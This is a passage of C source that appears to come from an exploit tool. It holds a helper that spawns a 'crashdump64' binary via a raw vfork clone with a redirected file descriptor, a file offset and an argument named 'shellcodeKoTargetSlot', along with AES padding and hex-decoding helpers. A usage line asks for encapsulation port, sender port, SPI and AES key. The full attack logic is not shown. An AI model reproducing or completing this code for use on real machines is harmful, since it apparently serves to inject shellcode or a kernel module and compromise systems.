 *     int: waitpid status, or -1 on clone or wait failure.
 */
static int spawnCrashDump(
    off_t fileOffset,
    int writeFd,
    int targetFd,
    const char *mode
) {
    char offsetString[24];
    snprintf(offsetString, sizeof(offsetString), "%ld", (long)fileOffset);

    int childPid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (childPid < 0) {
        printf("vfork failed: %s\n", strerror(errno));
        return -1;
    }

    if (childPid == 0) {
        if (writeFd != targetFd && dup2(writeFd, targetFd) < 0) {
            _exit(1);
        }
        if (mode != NULL) {
            execl(CRASH_DUMP_PATH, "crashdump64", offsetString,
                  shellcodeKoTargetSlot, mode, NULL);
        } else {
            execl(CRASH_DUMP_PATH, "crashdump64", offsetString,
                  shellcodeKoTargetSlot, NULL);
        }
        _exit(1);
    }

    int waitStatus = -1;
    if (TEMP_FAILURE_RETRY(waitpid(childPid, &waitStatus, 0)) < 0) {
        printf("waitpid failed: %s\n", strerror(errno));
        return -1;
    }

    return waitStatus;
}

/**
 * Allocate a zero-padded copy of sourceBytes rounded up to a 16-byte multiple.
 * Caller owns the returned buffer and must pass it to free().
 *
 * Parameters:
 *     Mandatory:
 *         - sourceBytes (const char *): Input bytes to copy.
 *         - sourceLength (size_t): Input byte count.
 *         - paddedLength (size_t *): Receives padded allocation size.
 * Returns:
 *     char *: Allocated buffer, or NULL on allocation failure.
 */
static char *padToBlockSize(
    const char *sourceBytes,
    size_t sourceLength,
    size_t *paddedLength
) {
    size_t padded = (sourceLength + (AES_BLOCK_BYTES - 1)) & ~(size_t)(AES_BLOCK_BYTES - 1);
    char *buffer = calloc(1, padded);
    if (buffer != NULL) {
        memcpy(buffer, sourceBytes, sourceLength);
    }
    *paddedLength = padded;

    return buffer;
}

/**
 * Decode an exact-length hexadecimal string into raw bytes.
 *
 * Parameters:
 *     Mandatory:
 *         - hexString (const char *): Input hex string of length byteCount * 2.
 *         - outputBytes (uint8_t *): Receives decoded bytes.
 *         - byteCount (size_t): Expected number of output bytes.
 * Returns:
 *     int: 0 on success, -1 on length or syntax error.
 */
static int hexToBytes(
    const char *hexString,
    uint8_t *outputBytes,
    size_t byteCount
) {
    if (strlen(hexString) != byteCount * 2) {
        return -1;
    }
    for (size_t byteIndex = 0; byteIndex < byteCount; byteIndex++) {
        unsigned int parsedByte = 0;
        if (sscanf(hexString + byteIndex * 2, "%2x", &parsedByte) != 1) {
            return -1;
        }
        outputBytes[byteIndex] = (uint8_t)parsedByte;
    }

    return 0;
}

/**
 * Print supported command-line syntax to stderr.
 *
 * Parameters:
 *     Mandatory:
 *         - programName (const char *): argv[0] executable path.
 */
static void printUsage(
    const char *programName
) {
    fprintf(
        stderr,
        "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n",
        programName
    );
}
